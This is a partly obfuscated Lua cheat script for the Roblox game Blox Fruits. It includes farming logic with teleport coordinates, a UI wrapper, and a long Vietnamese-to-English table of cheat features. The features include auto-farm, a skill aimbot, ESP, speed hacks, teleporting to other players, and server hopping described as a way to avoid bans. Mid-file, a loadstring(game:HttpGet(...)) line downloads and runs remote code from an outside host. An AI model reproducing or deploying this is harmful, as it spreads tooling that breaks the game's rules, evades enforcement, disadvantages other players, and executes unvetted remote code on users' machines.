
				return v26
			end

			return { Mob = "Water Fighter", NameQuest = "ForgottenQuest", ID = 2 }
		end

		return { Mob = "Galley Captain", NameQuest = "FountainQuest", ID = 2 }
	end

	Players = v156
	v156 = bit32.bxor(Players, 262852568)

	function QuestNeta()
		local v26 = GetQuests()

		if not v26 then
			return nil
		end

		if not v26.Mob then
			return nil
		end

		return { v26.Mob, v26.ID, v26.NameQuest, v157(v26.Mob), v24[v26.NameQuest] }
	end

	function MaterialMon()
		local localPlayer = game.Players.LocalPlayer

		if not localPlayer.Character then
			return
		end

		if not localPlayer.Character:FindFirstChild("HumanoidRootPart") then
			return
		end

		if World1 then
			if SelectMaterial == "Angel Wings" then
				MMon = { "Royal Squad", "Royal Soldier", "Wysper", "Shanda", "Thunder God" }
				MPos = CFrame.new(-7762.85, 5644.91, -1883.59)
			elseif SelectMaterial == "Leather + Scrap Metal" then
				MMon = { "Brute", "Pirate" }
				MPos = CFrame.new(-1145, 15, 4350)
			elseif SelectMaterial == "Magma Ore" then
				MMon = { "Military Soldier", "Military Spy", "Magma Admiral" }
				MPos = CFrame.new(-5815, 84, 8820)
			else
				if SelectMaterial ~= "Fish Tail" then
					return
				end

				MMon = { "Fishman Warrior", "Fishman Commando", "Fishman Lord" }
				MPos = CFrame.new(61123, 19, 1569)
			end
		elseif World2 then
			if SelectMaterial == "Leather + Scrap Metal" then
				MMon = { "Marine Captain" }
				MPos = CFrame.new(-2010.5059814453125, 73.00115966796875, -3326.620849609375)
			elseif SelectMaterial == "Magma Ore" then
				MMon = { "Magma Ninja", "Lava Pirate" }
				MPos = CFrame.new(-5428, 78, -5959)
			elseif SelectMaterial == "Ectoplasm" then
				MMon = { "Ship Deckhand", "Ship Engineer", "Ship Steward", "Ship Officer" }
				MPos = CFrame.new(911.35827636719, 125.95812988281, 33159.5390625)
			elseif SelectMaterial == "Mystic Droplet" then
				MMon = { "Water Fighter" }
				MPos = CFrame.new(-3385, 239, -10542)
			elseif SelectMaterial == "Radioactive Material" then
				MMon = { "Factory Staff" }
				MPos = CFrame.new(295, 73, -56)
			else
				if SelectMaterial ~= "Vampire Fang" then
					return
				end

				MMon = { "Vampire" }
				MPos = CFrame.new(-6033, 7, -1317)
			end
		else
			if not World3 then
				return
			end

			if SelectMaterial == "Scrap Metal" then
				MMon = { "Jungle Pirate", "Forest Pirate" }
				MPos = CFrame.new(-3065801 / 256, 331.7734069824219, -10620.0302734375)
			elseif SelectMaterial == "Fish Tail" then
				MMon = { "Fishman Raider", "Fishman Captain" }
				MPos = CFrame.new(-10993, 332, -8940)
			elseif SelectMaterial == "Conjured Cocoa" then
				MMon = { "Chocolate Bar Battler", "Cocoa Warrior" }
				MPos = CFrame.new(620.6344604492188, 78.93644714355469, -6441661 / 512)
			elseif SelectMaterial == "Dragon Scale" then
				MMon = { "Dragon Crew Archer", "Dragon Crew Warrior" }
				MPos = CFrame.new(6594, 383, 139)
			elseif SelectMaterial == "Gunpowder" then
				MMon = { "Pistol Billionaire" }
				MPos = CFrame.new(-84.8556900024414, 85.62061309814453, 6132.0087890625)
			elseif SelectMaterial == "Mini Tusk" then
				MMon = { "Mythological Pirate" }
				MPos = CFrame.new(-13545, 470, -6917)
			else
				if SelectMaterial ~= "Demonic Wisp" then
					return
				end

				MMon = { "Demonic Soul" }
				MPos = CFrame.new(-9505.8720703125, 172.10482788085938, 6158.9931640625)
			end
		end

		SP = "Default"
	end

	local v26 = loadstring(game:HttpGet("https://cdnrealkidhub.pages.dev/UINIU.LUA"))()

-- Kasumi UI compatibility layer for the existing sv.lua controls.
-- The farming/gameplay callbacks below this section are intentionally left unchanged.
do
    local Kasumi = v26
    assert(type(Kasumi) == "table" and type(Kasumi.CreateWindow) == "function",
        "Kasumi UI failed to load: CreateWindow is unavailable")
    local nativeCreateWindow = Kasumi.CreateWindow
    local lastNativeWindow

    function Kasumi.CreateWindow(_, config)
        config = config or {}
        local native = nativeCreateWindow(Kasumi, {
            Name = config.Title or "RealKid Hub",
            Subtitle = config.SubTitle or "Blox Fruits",
            Theme = "Ice",
            ToggleKey = Enum.KeyCode.LeftControl,
            Effects = false,
        })

        lastNativeWindow = native
        lastNativeWindow = native
        local compatWindow = {}

        function compatWindow:AddTab(tabData)
            tabData = type(tabData) == "table" and tabData or { Title = tostring(tabData) }
            local iconMap = {
                info = "ⓘ", server = "▤", swords = "⚔", home = "◆",
                scroll = "▧", pencil = "✎", skull = "☠", anchor = "⚓",
                bookopen = "▤", cherry = "✦", locate = "⌖", signal = "◎",
                cloudmoon = "◇", puzzle = "♢", bone = "☠", settings = "⚙",
                bell = "♣",
            }
            local requestedIcon = tabData.Icon or "ⓘ"
            local nativeTab = native:AddTab({
                Name = tabData.Title or tabData.Name or "Tab",
                Icon = iconMap[string.lower(tostring(requestedIcon))] or requestedIcon,
            })

            local group = {}

            function nativeTab:AddLeftGroupbox(sectionName)
                if sectionName and sectionName ~= "" then
                    pcall(function() nativeTab:AddSection(sectionName) end)
                end
                return group
            end

            function group:AddSection(sectionName)
                return nativeTab:AddSection(tostring(sectionName or ""))
            end

            function group:AddLabel(labelText)
                labelText = tostring(labelText or "")
                local title, body = labelText:match("^([^\n]*)\n(.*)$")
                local paragraph = nativeTab:AddParagraph(title or labelText, body or "")
                local proxy = {}
                function proxy:SetText(value)
                    value = tostring(value or "")
                    local t, d = value:match("^([^\n]*)\n(.*)$")
                    if paragraph.SetTitle then pcall(paragraph.SetTitle, paragraph, t or value) end
                    if paragraph.SetDesc then pcall(paragraph.SetDesc, paragraph, d or "") end
                end
                function proxy:Set(value) proxy:SetText(value) end
                return proxy
            end

            function group:AddToggle(nameOrData, maybeData)
                local data = maybeData or nameOrData or {}
                data = type(data) == "table" and data or {}
                local control = nativeTab:AddToggle({
                    Name = data.Title or data.Name or "Toggle",
                    Default = data.Default == true,
                    Flag = data.Flag,
                    Callback = data.Callback or function() end,
                })
                local proxy = {}
                function proxy:SetStage(value)
                    if control and control.SetValue then control:SetValue(value == true)
                    elseif control and control.Set then control:Set(value == true) end
                end
                function proxy:SetValue(value) proxy:SetStage(value) end
                function proxy:Set(value) proxy:SetStage(value) end
                return proxy
            end

            function group:AddButton(data)
                data = data or {}
                return nativeTab:AddButton({
                    Name = data.Title or data.Name or "Button",
                    Callback = data.Callback or function() end,
                    Debounce = data.Debounce,
                })
            end

            function group:AddSlider(data)
                data = data or {}
                local control = nativeTab:AddSlider({
                    Name = data.Title or data.Name or "Slider",
                    Min = tonumber(data.Min) or 0,
                    Max = tonumber(data.Max) or 100,
                    Increment = tonumber(data.Increment) or 1,
                    Default = tonumber(data.Default) or 0,
                    Flag = data.Flag,
                    Callback = data.Callback or function() end,
                })
                local proxy = {}
                function proxy:SetValue(value)
                    if control and control.SetValue then control:SetValue(value)
                    elseif control and control.Set then control:Set(value) end
                end
                function proxy:Set(value) proxy:SetValue(value) end
                return proxy
            end

            function group:AddDropdown(nameOrData, maybeData)
                local data = maybeData or nameOrData or {}
                data = type(data) == "table" and data or {}
                local control = nativeTab:AddDropdown({
                    Name = data.Title or data.Name or "Dropdown",
                    Options = data.Values or data.Options or {},
                    Default = data.Default,
                    MultiSelect = data.Multi == true,
                    Flag = data.Flag,
                    Callback = data.Callback or function() end,
                })
                local proxy = {}
                function proxy:SetValue(value)
                    if control and control.SetValue then control:SetValue(value)
                    elseif control and control.Set then control:Set(value) end
                end
                function proxy:Set(value) proxy:SetValue(value) end
                function proxy:Refresh(options, selected)
                    if control and control.GetNewList then control:GetNewList(options or {}) end
                    if selected ~= nil then proxy:SetValue(selected) end
                end
                return proxy
            end

            function group:AddInput(nameOrData, maybeData)
                local data = maybeData or nameOrData or {}
                data = type(data) == "table" and data or {}
                local control = nativeTab:AddTextBox({
                    Name = data.Title or data.Name or "Text",
                    Placeholder = data.Placeholder or "",
                    Default = data.Default or "",
                    Flag = data.Flag,
                    Callback = data.Callback or function() end,
                })
                local proxy = {}
                function proxy:SetValue(value)
                    if control and control.SetValue then control:SetValue(value)
                    elseif control and control.Set then control:Set(value) end
                end
                return proxy
            end

            return nativeTab
        end

        function compatWindow:NewMinimizer()
            return { CreateMobileMinimizer = function() end }
        end

        function compatWindow:Notify(data)
            data = data or {}
            pcall(function()
                native:Notify({
                    Title = data.Title or "Notification",
                    Text = data.Content or data.Desc or "",
                    Duration = data.Duration or 3,
                })
            end)
        end

        return compatWindow
    end

    Kasumi.Notify = function(_, data)
        if not lastNativeWindow then return end
        data = data or {}
        pcall(function()
            lastNativeWindow:Notify({
                Title = data.Title or "Notification",
                Text = data.Desc or data.Text or "",
                Duration = data.Duration or 3,
            })
        end)
    end
end
	getgenv().Flags = getgenv().Flags or {}
	getgenv().FarmToggleStates = {}
	local HttpService = game:GetService("HttpService")
	local v27 = {}
	v27["Đã tắt Auto CDK Fully."] = "CDK fully disabled."
	v27["Tự lấy CDK khi có 2 kiếm đủ 350 mastery"] = "Automatically obtain CDK when both swords reach 350 mastery"
	v27["Đã có Cursed Dual Katana."] = "Cursed Dual Katana obtained."
	v27["Cần có Yama và Tushita."] = "Yama and Tushita are required."
	v27["Cần Yama và Tushita đạt 350 mastery."] = "Yama and Tushita need 350 mastery each."
	v27["Đang mở cửa CDK..."] = "Opening the CDK door..."
	v27["CDK: Bệ kiếm / nhiệm vụ cuối"] = "CDK: Pedestals / final quest"
	v27["Đang nhận nhiệm vụ Tushita..."] = "Starting the Tushita trial..."
	v27["Đang nhận nhiệm vụ Yama..."] = "Starting the Yama trial..."
	v27["CDK: Nhiệm vụ Tushita"] = "CDK: Tushita quests"
	v27["CDK: Nhiệm vụ Yama"] = "CDK: Yama quests"
	v27["Chưa xử lý được nhiệm vụ CDK."] = "Unable to process the CDK quest."
	v27["Tự động né khi đối thủ dùng chiêu trong trận đấu sau trial"] = "Automatically dodge enemy skills during the fight after trials"
	v27["Hoạt động với Trái Gravity 100 mastery"] = "Works with Gravity Fruit at 100 mastery"
	v27["Bạn không có Hunter Cape. Tốc độ tối đa là 200 stud/giây."] = "You do not own a Hunter Cape. Tween speed is limited to 200 studs/s."
	v27["Chưa trang bị được Hunter Cape. Tốc độ tối đa là 200 stud/giây."] = "Unable to equip Hunter Cape. Tween speed is limited to 200 studs/s."
	v27["Đổi ngôn ngữ giao diện ngay lập tức."] = "Change the interface language instantly."
	v27["Tự đổi server sau khi đánh chết boss đã chọn. Cần bật Auto Farm Boss."] = "Switch servers after defeating the selected boss. Requires Auto Farm Boss."
	v27["Đang kiểm tra..."] = "Checking..."
	v27["Đang tải dữ liệu..."] = "Loading data..."
	v27["Đang đếm..."] = "Counting..."
	v27["Đang tính toán..."] = "Calculating..."
	v27["Không xác định"] = "Unknown"
	v27["Đang chờ tải Map..."] = "Waiting for the map to load..."
	v27["Bấm vào đây để copy script hop mới."] = "Click here to copy the new server hop script."
	v27["Đang tải tiến độ..."] = "Loading progress..."
	v27["Auto Secret Quest đang tắt."] = "Auto Secret Quest is disabled."
	v27["Bật Auto Secret Quest để kiểm tra hint server."] = "Enable Auto Secret Quest to check server hints."
	v27["Đang kiểm tra quest..."] = "Checking quests..."
	v27["Secret Quest chỉ hỗ trợ Sea 1."] = "Secret Quest only supports Sea 1."
	v27["Chưa có quest phù hợp; đang chờ sự kiện hoặc kiểm tra lại."] = "No suitable quest available. Waiting for an event or checking again."
	v27["Server chưa có hint sự kiện."] = "No event hint available on this server."
	v27["Không đọc được hint server."] = "Unable to read the server hint."
	v27["Server hiện chưa báo sự kiện qua hint."] = "No event has been announced through a server hint yet."
	v27["Không đọc được hint; chưa xác định có quest hay không."] = "Unable to read the hint. Quest availability is unknown."
	v27["Killed: Đang tải..."] = "Killed: Loading..."
	v27["Bones: Đang tải..."] = "Bones: Loading..."
	v27["Đã Spawn Boss !"] = "Boss spawned!"
	v27["Chưa chọn Boss"] = "No boss selected"
	v27["Đã Spawn!"] = "Spawned!"
	v27["Không có"] = "None"
	v27["Trạng thái: Đã đủ 4 mắt"] = "Status: All 4 eyes collected"
	v27["Điểm né hiện tại: Đang tải..."] = "Current dodges: Loading..."
	v27["Điểm né hiện tại: Không có dữ liệu"] = "Current dodges: No data"
	v27["Tiến độ Elite: Chưa có dữ liệu"] = "Elite progress: No data"
	v27["Quest Numbers: Đang kiểm tra..."] = "Quest Numbers: Checking..."
	v27["Quest Numbers: Chưa bắt đầu"] = "Quest Numbers: Not started"
	v27["Trạng Thái: Đang kiểm tra..."] = "Status: Checking..."
	v27["Chưa tìm thấy Dealer"] = "Dealer not found"
	v27["Không Có Trái"] = "No fruits found"
	v27["Đang tải dữ liệu từ Server..."] = "Loading data from the server..."
	v27["Đang cập nhật / Không có trái nào bán"] = "Updating / No fruits on sale"
	v27["🟢 Đã gạt cần"] = "🟢 Lever pulled"
	v27["🔴 Chưa gạt cần"] = "🔴 Lever not pulled"
	v27["🔴 Hiện tại không có chức năng nào được kích hoạt."] = "🔴 No features are currently active."
	v27["Join our discord community to receive information about the next update"] = "Join our Discord community for news about the next update"
	v27[""] = ""
	v27["Di Chuyển Map Id Vừa Chọn"] = "Join the selected Job ID"
	v27["Copy Job ID vào clipboard"] = "Copy the Job ID to the clipboard"
	v27["Tự động đổi server mỗi 30 phút để tránh bị reset hoặc ban"] = "Automatically switch servers every 30 minutes to avoid resets or bans"
	v27["Vào lại server hiện tại của bạn"] = "Rejoin your current server"
	v27["Chuyển sang một server công khai ngẫu nhiên"] = "Join a random public server"
	v27["Chuyển đến server có ít người chơi nhất"] = "Join the server with the fewest players"
	v27["Tìm server có ping thấp nhất (theo region)"] = "Find a low-ping server based on your region"
	v27["Chọn style muốn mua"] = "Select a fighting style to buy"
	v27["Tự động mua style đã chọn"] = "Automatically buy the selected fighting style"
	v27["Đổi tộc Tày (Rồng)"] = "Switch to the Draco race"
	v27["Mở Menu Hop Farm"] = "Open the Hop Farm menu"
	v27["Tự động mở Menu Hop Farm khi vào game"] = "Automatically open the Hop Farm menu when joining"
	v27["Chọn công cụ bạn muốn sử dụng"] = "Select the weapon type to use"
	v27["Hỗ trợ làm nhiệm vụ bí mật 39/39 quest"] = "Complete all 39 secret quests"
	v27["Chỉ tìm quest hint chưa xong mỗi giờ khi có. Cần bật Auto Secret Quest."] = "Find unfinished hourly hint quests when available. Requires Auto Secret Quest."
	v27["Chọn mục tiêu farm"] = "Select a farming target"
	v27["Tự động farm mục tiêu đã chọn"] = "Automatically farm the selected target"
	v27["Bỏ qua Cake Prince khi farm"] = "Skip Cake Prince while farming"
	v27["Chấp nhận nhiệm vụ Bone/Cake/Tyrant"] = "Accept quests for Bone/Cake/Tyrant farming"
	v27["Lựa chọn Boss muốn Farm"] = "Select a boss to farm"
	v27["Tự động nhận nhiệm vụ từ NPC trước khi đánh"] = "Automatically accept the NPC quest before attacking"
	v27["Tự động dịch chuyển và tiêu diệt Boss"] = "Automatically travel to and defeat the boss"
	v27["Farm Quái Và Đánh Boss"] = "Farm enemies and defeat the boss"
	v27["Phá Bình Triệu Hồi Boss"] = "Break pots to summon the boss"
	v27["Dùng Skull Guitar thay vì spam chiêu khi phá bình"] = "Use Skull Guitar instead of spamming skills to break pots"
	v27["Farm Xung Quanh"] = "Farm nearby enemies"
	v27["Auto Đánh Hải Tặc"] = "Automatically defeat pirates"
	v27["Chọn Nguyên Liệu"] = "Select a material"
	v27["Farm Nguyên Liệu"] = "Farm materials"
	v27["Farm Vật Chất Kì Dị"] = "Farm Ectoplasm"
	v27["Auto Hoàn Thành Nhiệm Vụ Bartilo"] = "Automatically complete the Bartilo quest"
	v27["Auto Nhiệm Vụ Công Dân"] = "Automatically complete the Citizen quest"
	v27["Huấn Luyện Hình Nộm"] = "Train with the Training Dummy"
	v27["Thu thập tất cả Berry trên Map"] = "Collect all berries on the map"
	v27["Đổi Server khi hết Berry"] = "Switch servers when no berries remain"
	v27["Nhặt Rương trong map"] = "Collect chests in map"
	v27["Bật để tự đổi Server khi nhặt đủ số lượng rương"] = "Automatically switch servers after collecting the specified number of chests"
	v27["Chọn % máu để bắt đầu dùng skill"] = "Set the health percentage at which to start using skills"
	v27["Cày thông thạo trái"] = "Train fruit mastery"
	v27["Cày thông thạo súng"] = "Train gun mastery"
	v27["Cày thông thạo tất cả kiểm"] = "Train mastery for all swords"
	v27["Tự động mở haki màu trên pháo đài"] = "Automatically activate the Aura color buttons at the castle"
	v27["Tự mở Haki màu và dùng God's Chalice gọi Rip Indra"] = "Activate the Aura color buttons and use God's Chalice to summon rip_indra"
	v27["Tự động farm Soul Reaper"] = "Automatically farm Soul Reaper"
	v27["Quay Xương"] = "Spend bones on random rewards"
	v27["Lọ Để Thử Vận May"] = "Try your luck at the gravestone"
	v27["Cầu Nguyện Hòn Đá (Bú Cần)"] = "Pray at the gravestone"
	v27["Tự động Triệu Hồi Dough King"] = "Automatically summon Dough King"
	v27["Mở raid Phonenix"] = "Unlock the Phoenix raid"
	v27["Tự động đánh Order"] = "Automatically defeat Order"
	v27["Teleport Barista Cousin"] = "Teleport to Barista Cousin"
	v27["Mua haki màu từ Barista Cousin"] = "Buy Aura colors from Barista Cousin"
	v27["Tự mua công thức haki từ Barista Cousin"] = "Automatically buy Aura recipes from Barista Cousin"
	v27["Tự động farm haki quan sát"] = "Automatically train Instinct"
	v27["Tự động chuyển server khi hết đòn né"] = "Switch servers when all Instinct dodges are used"
	v27["Tự động farm haki quan sát (V2)"] = "Automatically unlock Instinct V2"
	v27["Tự động farm Rainbow Colors"] = "Automatically unlock Rainbow Saviour Aura"
	v27["Nhận nhiệm vụ nhanh"] = "Quickly accept quests"
	v27["Tự động lên sea 2 (yêu cầu level 700)"] = "Automatically travel to the Second Sea (requires level 700)"
	v27["Tự động lên sea 3 (yêu cầu level 1500)"] = "Automatically travel to the Third Sea (requires level 1500)"
	v27["Auto Farm Elite Hunter"] = "Automatically farm Elite Hunters"
	v27["Farm Vua Bột"] = "Farm Dough King"
	v27["Tự động đánh Darkbeard"] = "Automatically defeat Darkbeard"
	v27["Tự động đánh Rip_indra"] = "Automatically defeat rip_indra"
	v27["Tự động tạo item Shark Anchor"] = "Automatically craft the item needed for Shark Anchor"
	v27["Đánh Nhà Máy tự động"] = "Automatically complete the Factory raid"
	v27["Làm mới danh sách người chơi"] = "Refresh the player list"
	v27["Bay đến người chơi đã chọn"] = "Fly to the selected player"
	v27["Rình tắm người chơi đã chọn"] = "Spectate the selected player"
	v27["Bật Aim Bot Skills"] = "Enable skill aimbot"
	v27["Thay đổi tốc độ di chuyển"] = "Change movement speed"
	v27["Chọn tốc độ di chuyển cho nhân vật"] = "Set your character's movement speed"
	v27["Bật/tắt nhảy cao"] = "Enable or disable higher jumps"
	v27["Chọn lực nhảy cho nhân vật"] = "Set your character's jump power"
	v27["Đi trên nước"] = "Walk on water"
	v27["Chọn loại cần câu để sử dụng"] = "Select a fishing rod"
	v27["Chọn loại mồi để sử dụng khi câu cá"] = "Select fishing bait"
	v27["Tự động dùng chiêu Z"] = "Automatically use the Z skill"
	v27["Tự nhận quest câu cá"] = "Automatically accept fishing quests"
	v27["Tự động bán cá mỗi 5 giây"] = "Automatically sell fish every 5 seconds"
	v27["Tự bay đến Golden Vortex để câu rương event"] = "Automatically fly to Golden Vortex to fish for event chests"
	v27["Tự động thực hiện câu cá"] = "Automatically fish"
	v27["Tự động bay đến vị trí NPC Sharkman Master"] = "Automatically fly to Sharkman Master"
	v27["Tự Động Vả Cá"] = "Automatically defeat fish"
	v27["Hiển thị vị trí Berries trên bản đồ"] = "Show berry locations on the map"
	v27["Hiển thị vị trí người chơi"] = "Show player locations"
	v27["Hiển thị vị trí rương"] = "Show chest locations"
	v27["Hiển thị vị trí Trái Ác Quỷ trên bản đồ"] = "Show fruit locations on the map"
	v27["Hiển thị vị trí các hòn đảo"] = "Show island locations"
	v27["Hiển thị vị trí hoa cho nhiệm vụ V2"] = "Show flower locations for the V2 quest"
	v27["Hiển thị vị trí NPC kiếm huyền thoại"] = "Show the Legendary Sword Dealer's location"
	v27["Hiển thị vị trí NPC bán màu Haki"] = "Show the Aura color dealer's location"
	v27["Hiển thị vị trí Gears (Rengoku, Leviathan...)"] = "Show gear locations (Rengoku, Leviathan, etc.)"
	v27["Hiển thị vị trí đảo sự kiện trên biển"] = "Show sea event island locations"
	v27["Hiển thị vị trí NPC bán Trái cấp cao"] = "Show the Advanced Fruit Dealer's location"
	v27["Tự động lấy đàn"] = "Automatically obtain Soul Guitar"
	v27["Cày nguyên liệu mua Đàn Cầu Đặc"] = "Farm materials needed for Soul Guitar"
	v27["Nói chuyện với cục đá từ xa"] = "Talk to the gravestone remotely"
	v27["Tự động lấy kiếm Tushita"] = "Automatically obtain Tushita"
	v27["Tự động lấy kiếm Yama"] = "Automatically obtain Yama"
	v27["Tự động mua kiếm huyền thoại"] = "Automatically buy legendary swords"
	v27["Mua kiếm huyền thoại"] = "Buy legendary swords"
	v27["Mua tam bảo kiếm"] = "Buy True Triple Katana"
	v27["Di chuyển đến người bán kiếm"] = "Travel to the sword dealer"
	v27["Tự động farm Saw Sword"] = "Automatically farm Shark Saw"
	v27["Tự động farm Saber Sword"] = "Automatically farm Saber"
	v27["Tự động farm Rengoku Sword"] = "Automatically farm Rengoku"
	v27["Tự động lấy key Rengoku"] = "Automatically obtain the Hidden Key for Rengoku"
	v27["Tự động farm Dark Blade V3"] = "Automatically unlock Dark Blade V3"
	v27["Tự động farm Midnight Blade"] = "Automatically farm Midnight Blade"
	v27["Tự động farm Darkbeard"] = "Automatically farm Darkbeard"
	v27["Tự động mở khóa Don Swan"] = "Automatically unlock Don Swan"
	v27["Tự động làm nhiệm vụ kính thiên nga"] = "Automatically complete the Swan Glasses quest"
	v27["Tự động farm Bigmom"] = "Automatically farm Big Mom"
	v27["Tự động farm Canvendish Sword"] = "Automatically farm Cavander"
	v27["Tự động farm Twin Hooks"] = "Automatically farm Twin Hooks"
	v27["Tự động farm Serpent Bow"] = "Automatically farm Serpent Bow"
	v27["Tự động farm Lei Accessory"] = "Automatically farm the Lei accessory"
	v27["Mở cửa hàng bán Trái Ác Quỷ"] = "Open the Blox Fruit shop"
	v27["Mua ngẫu nhiên trái ác quỷ"] = "Buy a random Blox Fruit"
	v27["Tự động mua trái ác quỷ ngẫu nhiên"] = "Automatically buy random Blox Fruits"
	v27["Cất trái ác quỷ"] = "Store Blox Fruits"
	v27["Tự động di chuyển đến trái ác quỷ"] = "Automatically travel to dropped fruits"
	v27["Chọn loại raid từ trái đang dùng"] = "Select the raid type for your equipped fruit"
	v27["Mua chip bằng beli"] = "Buy a raid chip with Beli"
	v27["Tự mua chip: raid thường dùng trái ≤1M; Dough/Phoenix dùng trái >1M và <2M."] = "Auto-buy raid chips: regular raids use fruits worth up to 1M; Dough/Phoenix use fruits worth over 1M and under 2M."
	v27["Tự đứng vào pad trống"] = "Automatically stand on an empty raid pad"
	v27["Chờ acc đã chọn ở Raid Summon, sau đó tự raid cùng nhau"] = "Wait for the selected accounts at Raid Summon, then raid together"
	v27["Bắt đầu Raid Và Dùng Kill Aura"] = "Start raids and use Kill Aura"
	v27["Tự động thức tỉnh ( sau khi raid)"] = "Automatically awaken your fruit after raids"
	v27["Vào Dungeons Map"] = "Enter the Dungeon map"
	v27["Tự vào pad trống, chọn độ khó và mở Dungeon"] = "Automatically enter an empty pad, select the difficulty, and start the Dungeon"
	v27["Tự vào pad của tài khoản đã chọn"] = "Automatically enter the selected account's pad"
	v27["Chọn các thẻ muốn nhặt tự động"] = "Select cards to pick automatically"
	v27["Ưu tiên thẻ đã chọn, không có thì chọn ngẫu nhiên một thẻ hợp lệ"] = "Prioritize selected cards; otherwise pick a random valid card"
	v27["Tự Động Farm + Qua Cửa"] = "Automatically farm and advance through doors"
	v27["Về Sea 1"] = "Travel to the First Sea"
	v27["Về Sea 2"] = "Travel to the Second Sea"
	v27["Về Sea 3"] = "Travel to the Third Sea"
	v27["Tự động di chuyển đến đảo đã chọn"] = "Automatically travel to the selected island"
	v27["Chọn số điểm cần cộng cho kỹ năng"] = "Set the number of stat points to allocate"
	v27["Tự động Lấy Tộc Người Máy V1"] = "Automatically obtain Cyborg V1"
	v27["Tự động lấy tộc Ghoul"] = "Automatically obtain the Ghoul race"
	v27["Tự động nâng cấp tộc lên V2 & V3"] = "Automatically upgrade your race to V2 and V3"
	v27["Tự động tìm đảo bí ẩn"] = "Automatically find Mirage Island"
	v27["Teleport đến chỗ cao nhất trên đảo"] = "Teleport to the island's highest point"
	v27["Nhặt gear xanh trên đảo"] = "Collect the Blue Gear on the island"
	v27["Thay đổi độ trong suốt của đảo để có thể nhìn thấy mọi thứ dễ dàng hơn"] = "Adjust island transparency to make objects easier to see"
	v27["Tự động dịch chuyển đến NPC Advanced Fruit Dealer"] = "Automatically travel to the Advanced Fruit Dealer"
	v27["Tự động nhặt kho báu trên đảo Mirage"] = "Automatically collect treasure on Mirage Island"
	v27["Nhìn vào Trăng và bật tộc V3"] = "Look at the moon and activate your V3 ability"
	v27["Tự động gạt cần"] = "Automatically pull the lever"
	v27["Cày Train Up Tộc V4"] = "Train your V4 transformation"
	v27["Tự chọn gear V4"] = "Automatically select V4 gears"
	v27["Tự mua gear V4 khi đủ điều kiện"] = "Automatically buy V4 gears when eligible"
	v27["Bay đến chỗ mua gear"] = "Fly to the gear upgrade location"
	v27["Bay lên đồng hồ"] = "Fly to the Ancient Clock"
	v27["Tự động bật V3 khi người khác bật"] = "Automatically activate V3 when another player does"
	v27["Tự động đến cửa tộc và hoàn thành thử thách up tộc"] = "Automatically go to your race door and complete the trial"
	v27["Tự reset sau khi hoàn thành trial"] = "Reset your character after completing the trial"
	v27["Bật chế độ tiêu diệt người chơi sau khi hoàn thành Race Trials"] = "Defeat other players after completing Race Trials"
	v27["Bật Chiêu Khi Farm Người Chơi"] = "Use skills when farming players"
	v27["Bật chế độ làm nhiệm vụ Dojo Belt"] = "Automatically complete Dojo Belt quests"
	v27["Bật chế độ farm Blaze Ember và tự động thu thập Blaze Ember"] = "Automatically farm and collect Blaze Embers"
	v27["Bật để tự động làm Nhiệm Vụ 1, tự động sự kiện Tiền Sử và thu thập Trứng Rồng"] = "Automatically complete Quest 1, the Prehistoric event, and collect Dragon Eggs"
	v27["Bật để tự động tiêu diệt Hải Tặc Rừng và thu thập Hoa Lửa"] = "Automatically defeat Forest Pirates and collect Fire Flowers"
	v27["Bật để tham gia sự kiện biển và tiêu diệt Terro Shark"] = "Automatically complete sea events and defeat Terrorsharks"
	v27["Tự craft Magnet, hoàn thành Prehistoric và Trial Draco V4"] = "Automatically craft the Magnet and complete Prehistoric Island and the Draco V4 trial"
	v27["Tự động hoàn thành Trial tộc Rồng"] = "Automatically complete the Draco trial"
	v27["Tự động luyện Draco V4"] = "Automatically train Draco V4"
	v27["Di chuyển đến cửa Draco"] = "Travel to the Draco trial door"
	v27["Nâng Cấp Võ Rồng V3"] = "Upgrade Dragon Talon to V3"
	v27["Chế Dragonheart"] = "Craft Dragonheart"
	v27["Chế Dragonstorm"] = "Craft Dragonstorm"
	v27["Chế Nam Châm Núi Lửa"] = "Craft a Volcanic Magnet"
	v27["Tự động farm nguyên liệu và chế tạo Nam Châm Núi Lửa"] = "Automatically farm materials and craft a Volcanic Magnet"
	v27["Tự craft Magnet, hoàn thành đảo, nhặt trứng xương rồi tìm đảo mới"] = "Craft a Magnet, complete the island, collect eggs and bones, then find another island"
	v27["Tự tìm và đến Đảo Tiền Sử"] = "Automatically find and travel to Prehistoric Island"
	v27["Tự kích hoạt Đảo Tiền Sử"] = "Automatically activate Prehistoric Island"
	v27["Bật để tự động vá khu núi lửa + tự động đánh Golem dung nham + tự động loại bỏ dung nham"] = "Automatically patch the volcano, defeat Lava Golems, and remove lava"
	v27["Dùng đàn bắn vá lỗ núi lửa"] = "Use Skull Guitar to patch volcanic vents"
	v27["Tự động thu thập Xương Khủng Long"] = "Automatically collect Dinosaur Bones"
	v27["Tự động thu thập Trứng Rồng"] = "Automatically collect Dragon Eggs"
	v27["Reset sau khi Volcano hoàn thành và đã nhặt thêm 5 xương, 1 trứng"] = "Reset after the Volcano event and collecting 5 more bones and 1 egg"
	v27["Reset khi hoàn thành Volcano, không thu thập xương khủng long và những thứ khác."] = "Reset after the Volcano event without collecting bones or other items"
	v27["Mua thuyền đã chọn"] = "Buy the selected boat"
	v27["Chọn Sea Level"] = "Select the sea danger level"
	v27["Tự đi ra biển bằng thuyền"] = "Automatically sail out to sea"
	v27["Reset về Tiki mua thuyền khi mất thuyền"] = "Reset to Tiki and buy a boat when your boat is lost"
	v27["Tăng tốc độ và hiệu suất thuyền"] = "Improve boat speed and performance"
	v27["Chọn các mục tiêu muốn farm (có thể chọn nhiều)"] = "Select one or more targets to farm"
	v27["Tự động thoát khỏi Rough Sea"] = "Automatically leave Rough Sea"
	v27["Chuyển Sang Trái Và Dùng M1 (chỉ áp dụng cho: Sea Beast, Leviathan, Fish Boat, Pirate Grand Brigade)"] = "Use fruit M1 attacks against Sea Beasts, Leviathan, Fish Boats, and Pirate Grand Brigades"
	v27["Chuyển Sang Súng Dùng M1 Và Chiêu"] = "Use gun M1 attacks and skills"
	v27["Săn Sea Event Multi"] = "Hunt sea events with multiple accounts"
	v27["Tự động farm các mục tiêu đã chọn"] = "Automatically farm the selected targets"
	v27["Đánh sự kiện biển đã chọn khi tìm Leviathan và Spy báo I don't know."] = "Fight selected sea events while finding Leviathan when Spy reports I don't know."
	v27["Chọn cuộn muốn chế"] = "Select a scroll to craft"
	v27["Tự chế cuộn đã chọn; chế cuộn cấp trước nếu cần mở khóa"] = "Craft the selected scroll; craft lower-tier scrolls first if needed to unlock it"
	v27["Hối lộ Thằng lol Npc"] = "Bribe the Spy NPC"
	v27["Tự động tìm Leviathan"] = "Automatically find Leviathan"
